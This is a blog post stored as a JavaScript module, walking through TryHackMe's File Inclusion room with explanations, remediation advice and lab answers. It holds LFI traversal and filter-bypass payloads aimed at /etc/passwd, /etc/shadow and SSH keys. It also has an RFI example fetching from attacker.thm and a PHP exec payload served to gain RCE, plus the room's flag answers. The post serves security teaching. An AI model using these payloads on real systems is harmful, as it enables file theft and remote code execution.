export default {
    id: 'file-inclusion',
    title: 'File Inclusion',
    category: 'TryHackMe',
    difficulty: 'Medium',
    tags: ['File Inclusion Vulnerabilities'],
    date: '2026-02-18T12:00:00',
    excerpt: 'Write up and walkthrough of File Inclusion room on TryHackMe.',
    content: `
This is a write up and walkthrough of the File Inclusion room on TryHackMe.

⸻⸻⸻⸻⸻

### Task 1 Introduction

**What is File inclusion?**
This room aims to equip you with the essential knowledge to exploit file inclusion vulnerabilities, including Local File Inclusion (LFI), Remote File Inclusion (RFI), and directory traversal. Also, we will discuss the risk of these vulnerabilities if they're found and the required remediation. We provide some practical examples of each vulnerability as well as hands-on challenges.

In some scenarios, web applications are written to request access to files on a given system, including images, static text, and so on via parameters. Parameters are query parameter strings attached to the URL that could be used to retrieve data or perform actions based on user input. The following diagram breaks down the essential parts of a URL.
<img src="/blogs/tryhackme/file-inclusion/dbf35cc4f35fde7a4327ad8b5a2ae2ec.png">

For example, parameters are used with Google searching, where \`GET\` requests pass user input into the search engine. \`https://www.google.com/search?q=TryHackMe\`. If you are not familiar with the topic, you can view the <a href="https://tryhackme.com/module/how-the-web-works">How The Web Works</a> module to understand the concept.  

Let's discuss a scenario where a user requests to access files from a webserver. First, the user sends an HTTP request to the webserver that includes a file to display. For example, if a user wants to access and display their CV within the web application, the request may look as follows, \`http://webapp.thm/get.php?file=userCV.pdf\`, where the \`file\` is the parameter and the \`userCV.pdf\`, is the required file to access.

**Why do File inclusion vulnerabilities happen?**
File inclusion vulnerabilities are commonly found and exploited in various programming languages for web applications, such as PHP that are poorly written and implemented. The main issue of these vulnerabilities is the input validation, in which the user inputs are not sanitized or validated, and the user controls them. When the input is not validated, the user can pass any input to the function, causing the vulnerability.

**What is the risk of File inclusion?**
By default, an attacker can leverage file inclusion vulnerabilities to leak data, such as code, credentials or other important files related to the web application or operating system. Moreover, if the attacker can write files to the server by any other means, file inclusion might be used in tandem to gain remote command execution (RCE).

⸻⸻⸻⸻⸻

### Task 2 Deploy the VM

This task is for setting up the virtual machine provided in the room.

**Answer:** No answer needed

⸻⸻⸻⸻⸻

### Task 3 Path Traversal

**Path Traversal**
Also known as \`Directory traversal\`, a web security vulnerability allows an attacker to read operating system resources, such as local files on the server running an application. The attacker exploits this vulnerability by manipulating and abusing the web application's URL to locate and access files or directories stored outside the application's root directory.

Path traversal vulnerabilities occur when the user's input is passed to a function such as file\_get\_contents in PHP. It's important to note that the function is not the main contributor to the vulnerability. Often poor input validation or filtering is the cause of the vulnerability. In PHP, you can use the file\_get\_contents to read the content of a file. You can find more information about the function <a href="https://www.php.net/manual/en/function.file-get-contents.php">here</a>.

The following graph shows how a web application stores files in \`/var/www/app\`. The happy path would be the user requesting the contents of userCV.pdf from a defined path \`/var/www/app/CVs\`.
<img src="/blogs/tryhackme/file-inclusion/45d9c1baacda290c1f95858e27f740c9.png">

We can test out the URL parameter by adding payloads to see how the web application behaves. Path traversal attacks, also known as the \`dot-dot-slash\` attack, take advantage of moving the directory one step up using the double dots \`../\`. If the attacker finds the entry point, which in this case \`get.php?file=\`, then the attacker may send something as follows, \`http://webapp.thm/get.php?file=../../../../etc/passwd\`.

Suppose there isn't input validation, and instead of accessing the PDF files at \`/var/www/app/CVs\` location, the web application retrieves files from other directories, which in this case \`/etc/passwd\`. Each \`..\` entry moves one directory until it reaches the root directory \`/\`. Then it changes the directory to \`/etc\`, and from there, it read the \`passwd\` file.

As a result, the web application sends back the file's content to the user.

Similarly, if the web application runs on a Windows server, the attacker needs to provide Windows paths. For example, if the attacker wants to read the \`boot.ini\` file located in \`c:\\boot.ini\`, then the attacker can try the following depending on the target OS version:

\`http://webapp.thm/get.php?file=../../../../boot.ini\` or
\`http://webapp.thm/get.php?file=../../../../windows/win.ini\`

The same concept applies here as with Linux operating systems, where we climb up directories until it reaches the root directory, which is usually .

Sometimes, developers will add filters to limit access to only certain files or directories. Below are some common OS files you could use when testing.
[table]
Location | Description
\`/etc/issue\` | contains a message or system identification to be printed before the login prompt.
\`/etc/profile\` | controls system-wide default variables, such as Export variables, File creation mask (umask), Terminal types, Mail messages to indicate when new mail has arrived
\`/proc/version\` | specifies the version of the Linux kernel
\`etc/passwd\` | has all registered users that have access to a system
\`/etc/shadow\` | contains information about the system's users' passwords
\`/root/.bash\_history\` | contains the history commands for \`root\` user
\`/var/log/dmessage\` | contains global system messages, including the messages that are logged during system startup
\`/var/mail/root\` | all emails for \`root\` user
\`/root/.ssh/id\_rsa\` | Private SSH keys for a root or any known valid user on the server
\`/var/log/apache2/access.log\` | the accessed requests for \`Apache\` web server
\`C:\\boot.ini\` | contains the boot options for computers with BIOS firmware
[/table]

**Answer the questions below**⸻⸻⸻⸻⸻

What function causes path traversal vulnerabilities in PHP?
**Answer:** file\_get\_contents

⸻⸻⸻⸻⸻

### Task 4 Local File Inclusion - LFI

**Local File Inclusion (LFI)**
LFI attacks against web applications are often due to a developers' lack of security awareness. With PHP, using functions such as \`include\`, \`require\`, \`include\_once\`, and \`require\_once\` often contribute to vulnerable web applications. In this room, we'll be picking on PHP, but it's worth noting LFI vulnerabilities also occur when using other languages such as ASP, JSP, or even in Node.js apps. LFI exploits follow the same concepts as path traversal.

In this section, we will walk you through various \`LFI\` scenarios and how to exploit them.

**#1.** Suppose the web application provides two languages, and the user can select between the \`EN\` and \`AR\`.
\`\`\`
<?PHP 
	include($\_GET["lang"]);
?>
\`\`\`

The PHP code above uses a \`GET\` request via the URL parameter \`lang\` to include the file of the page. The call can be done by sending the following HTTP request as follows: \`http://webapp.thm/index.php?lang=EN.php\` to load the English page or \`http://webapp.thm/index.php?lang=AR.php\` to load the Arabic page, where \`EN.php\` and \`AR.php\` files exist in the same directory.

Theoretically, we can access and display any readable file on the server from the code above if there isn't any input validation. Let's say we want to read the \`/etc/passwd\` file,  which contains sensitive information about the users of the Linux operating system, we can try the following: \`http://webapp.thm/get.php?file=/etc/passwd\`.

In this case, it works because there isn't a directory specified in the include function and no input validation.

**#2.** Next, in the following code, the developer decided to specify the directory inside the function.
\`\`\`
<?PHP 
	include("languages/". $\_GET['lang']); 
?>
\`\`\`

In the above code, the developer decided to use the \`include\` function to call \`PHP\` pages in the \`languages\` directory only via \`lang\` parameters.

If there is no input validation, the attacker can manipulate the URL by replacing the \`lang\` input with other OS-sensitive files such as \`/etc/passwd\`.

Again the payload looks similar to the \`path traversal\`, but the include function allows us to include any called files into the current page. The following will be the exploit:
\`http://webapp.thm/index.php?lang=../../../../etc/passwd\`

**Answer the questions below**⸻⸻⸻⸻⸻

Give Lab #1 a try to read **/etc/passwd**. What would the request URI be?
**Answer:** /lab1.php?file=/etc/passwd

In Lab #2, what is the directory specified in the include function?
**Answer:** includes

⸻⸻⸻⸻⸻

### Task 5 Local File Inclusion - LFI Continued

In this task, we go a little bit deeper into LFI. We discussed a couple of techniques to bypass the filter within the include function.

**#3.** In the first two cases, we checked the code for the web app, and then we knew how to exploit it. However, in this case, we are performing black box testing, in which we don't have the source code. In this case, errors are significant in understanding how the data is passed and processed into the web app.

In this scenario, we have the following entry point: \`http://webapp.thm/index.php?lang=EN\`. If we enter an invalid input, such as THM, we get the following error
\`Warning: include(languages/THM.php): failed to open stream: No such file or directory in /var/www/html/THM-4/index.php on line 12\`

The error message discloses significant information. By entering THM as input, an error message shows what the include function looks like: \`include(languages/THM.php);\`.

If you look at the directory closely, we can tell the function includes files in the languages directory is adding .php at the end of the entry. Thus the valid input will be something as follows: \`index.php?lang=EN\`, where the file EN is located inside the given languages directory and named \`EN.php\`.

Also, the error message disclosed another important piece of information about the full web application directory path which is \`/var/www/html/THM-4/\`.

To exploit this, we need to use the \`../\` trick, as described in the directory traversal section, to get out the current folder. Let's try the following:
\`http://webapp.thm/index.php?lang=../../../../etc/passwd\`

Note that we used 4 \`../\` because we know the path has four levels \`/var/www/html/THM-4\`. But we still receive the following error:
\`Warning: include(languages/../../../../../etc/passwd.php): failed to open stream: No such file or directory in /var/www/html/THM-4/index.php on line 12\`

It seems we could move out of the PHP directory but still, the include function reads the input with \`.php\` at the end! This tells us that the developer specifies the file type to pass to the include function. To bypass this scenario, we can use the NULL BYTE, which is \`%00\`.

Using null bytes is an injection technique where URL-encoded representation such as %00 or 0x00 in hex with user-supplied data to terminate strings. You could think of it as trying to trick the web app into disregarding whatever comes after the Null Byte.

By adding the Null Byte at the end of the payload, we tell the include function to ignore anything after the null byte which may look like:

\`include("languages/../../../../../etc/passwd%00").".php");\` which is equivalent to \`include("languages/../../../../../etc/passwd");\`

**Note:** the %00 trick is fixed and not working with PHP 5.3.4 and above.

**#4.** In this section, the developer decided to filter keywords to avoid disclosing sensitive information! The \`/etc/passwd\` file is being filtered. There are two possible methods to bypass the filter. First, by using the NullByte %00 or the current directory trick at the end of the filtered keyword \`/..\`. The exploit will be similar to \`http://webapp.thm/index.php?lang=/etc/passwd/\`. We could also use \`http://webapp.thm/index.php?lang=/etc/passwd%00\`.

To make it clearer, if we try this concept in the file system using \`cd ..\`, it will get you back one step; however, if you do \`cd .\`, it stays in the current directory. Similarly, if we try \`/etc/passwd/..\`, it results to be \`/etc/\` nd that's because we moved one to the root. Now if we try \`/etc/passwd/.\`, the result will be \`/etc/passwd\` since dot refers to the current directory.

**#5.** Next, in the following scenarios, the developer starts to use input validation by filtering some keywords. Let's test out and check the error message!

\`http://webapp.thm/index.php?lang=../../../../etc/passwd\`

We got the following error!

\`Warning: include(languages/etc/passwd): failed to open stream: No such file or directory in /var/www/html/THM-5/index.php on line 15\`

If we check the warning message in the \`include(languages/etc/passwd)\` section, we know that the web application replaces the \`../\` with the empty string. There are a couple of techniques we can use to bypass this.

First, we can send the following payload to bypass it: \`....//....//....//....//....//etc/passwd\`.

Why did this work?

This works because the PHP filter only matches and replaces the first subset string \`../\` it finds and doesn't do another pass, leaving what is pictured below.
<img src="/blogs/tryhackme/file-inclusion/30d3bf0341ba99485c5f683a416a056d.png">

**#6.**Finally, we'll discuss the case where the developer forces the include to read from a defined directory! For example, if the web application asks to supply input that has to include a directory such as: \`http://webapp.thm/index.php?lang=languages/EN.php\` then, to exploit this, we need to include the directory in the payload like so: \`?lang=languages/../../../../../etc/passwd\`.

**Answer the questions below**⸻⸻⸻⸻⸻

Give Lab #3 a try to read **/etc/passwd**. What is the request look like?
**Answer:** /lab3.php?file=../../../../etc/passwd%

Which function is causing the directory traversal in Lab #4?
**Answer:** file\_get\_contents

Try out Lab #6 and check what is the directory that has to be in the input field?
**Answer:** THM-profile

Try out Lab #6 and read **/etc/os-release**. What is the **VERSION\_ID** value?
**Answer:** 12.04
**Reason:** Use \`?file=THM-profile/../../../../etc/os-release%00\` on the link itself instead of using the lab page.

⸻⸻⸻⸻⸻

### Task 6 Remote File Inclusion - RFI

**Remote File Inclusion - RFI**
Remote File Inclusion (RFI) is a technique to include remote files into a vulnerable application. Like LFI, the RFI occurs when improperly sanitizing user input, allowing an attacker to inject an external URL into **include** function. One requirement for RFI is that the \`allow\_url\_fopen\` option needs to be \`on\`.

The risk of RFI is higher than LFI since RFI vulnerabilities allow an attacker to gain Remote Command Execution (RCE) on the server. Other consequences of a successful RFI attack include:
- Sensitive Information Disclosure
- Cross-site Scripting (XSS)
- Denial of Service (DoS)

An external server must communicate with the application server for a successful RFI attack where the attacker hosts malicious files on their server. Then the malicious file is injected into the include function via HTTP requests, and the content of the malicious file executes on the vulnerable application server.

**RFI steps**
<img src="/blogs/tryhackme/file-inclusion/b0c2659127d95a0b633e94bd00ed10e0.png">

The figure above is an example of steps for a successful RFI attack! Let's say that the attacker hosts a PHP file on their own server \`http://attacker.thm/cmd.txt\` where \`cmd.txt\` contains a printing message \`Hello THM\`.

\`<?PHP echo "Hello THM"; ?>\`

First, the attacker injects the malicious URL, which points to the attacker's server, such as \`http://webapp.thm/index.php?lang=http://attacker.thm/cmd.txt\`. If there is no input validation, then the malicious URL passes into the include function. Next, the web app server will send a \`GET\` request to the malicious server to fetch the file. As a result, the web app includes the remote file into include function to execute the PHP file within the page and send the execution content to the attacker. In our case, the current page somewhere has to show the \`Hello THM\` message.

⸻⸻⸻⸻⸻

### Task 7 Remediation

As a developer, it's important to be aware of web application vulnerabilities, how to find them, and prevention methods. To prevent the file inclusion vulnerabilities, some common suggestions include:
1. Keep system and services, including web application frameworks, updated with the latest version.
2. Turn off PHP errors to avoid leaking the path of the application and other potentially revealing information.
3. A Web Application Firewall (WAF) is a good option to help mitigate web application attacks.
4. Disable some PHP features that cause file inclusion vulnerabilities if your web app doesn't need them, such as \`allow\_url\_fopen\` on and \`allow\_url\_include\`.
5. Carefully analyze the web application and allow only protocols and PHP wrappers that are in need.
6. Never trust user input, and make sure to implement proper input validation against file inclusion.
7. Implement whitelisting for file names and locations as well as blacklisting.

⸻⸻⸻⸻⸻

### Task 8 Challenge

Great Job! Now apply the techniques you've learned to capture the flags! Familiarizing yourself with <a href="https://tryhackme.com/room/httpindetail">HTTP Web basics</a> could help you complete these challenges.

**Steps for testing for LFI**
1. Find an entry point that could be via \`GET\`, \`POST\`, \`COOKIE\`, or HTTP header values!
2. Enter a valid input to see how the web server behaves.
3. Enter invalid inputs, including special characters and common file names.
4. Don't always trust what you supply in input forms is what you intended! Use either a browser address bar or a tool such as Burpsuite.
5. Look for errors while entering invalid input to disclose the current path of the web application; if there are no errors, then trial and error might be your best option.
6. Understand the input validation and if there are any filters!
7. Try the inject a valid entry to read sensitive files

**Answer the questions below**⸻⸻⸻⸻⸻

Capture Flag1 at /etc/flag1
**Answer:** F1x3d-iNpu7-f0rrn
**Reason:**
1. Open BurpSuite.
2. On the browser, open the lab page and proxy server.
3. Enter in the form \`../../../etc/flag1\`.
4. Intercept the request in BurpSuite and change the method to \`POST\`.
5. Forward the request and the flag should show up.

Capture Flag2 at /etc/flag2
**Answer:** c00k13\_i5\_yuMmy1
**Reason:**
1. Go to Inspect on the browser and go to the Storage tab.
2. Under the Cookies section, change the value of the cookie to the payload \`../../../../etc/flag2\` and we can see that the webpage automatically append \`.php\` to the end of the payload.
3. We can change the payload to \`../../../../etc/flag2%00\` to nullify the \`.php\` and we can see the flag appear on the page.

Capture Flag3 at /etc/flag3
**Answer:** P0st\_1s\_w0rk1in9
**Reason:**
1. Open BurpSuite.
2. On the browser, open the lab page and proxy server.
3. Enter in the form \`../../../etc/flag3\`. We can see that the page returns an error with no directory traversal or numbers with the \`GET\` method.
4. We can try to intercept the request in BurpSuite and change the method to \`POST\`. Now, we can see that there is a directory traversal and the webpage automatically appends \`.php\` to the end of the payload.
5. We can change the payload to \`../../../../etc/flag3%00\` to nullify the \`.php\` by attached the payload right into the link itself instead of through the form. Then, we intercep the request in BurpSuite and change the method to \`POST\`. Now, we can see the flag appear on the page.

Gain RCE in **Lab #Playground** \`/playground.php\` with RFI to execute the \`hostname\` command. What is the output?
**Answer:** lfi-vm-thm-f8c5b1a78692
**Reason:**
1. First, start a server using \`python3 -m http.server 8000\`.
2. Then, create a payload using PHP to execute the \`hostname\` command and save it as \`payload.php\`. Remember to put the payload in the same folder as the server.
\`\`\`
<?php
print exec('hostname');
?>
\`\`\`
3. Go to the form on the lab page and enter in the payload \`http://MACHINE\_IP:8000/payload.php\` and we can see that the flag appear on the page.
`
}
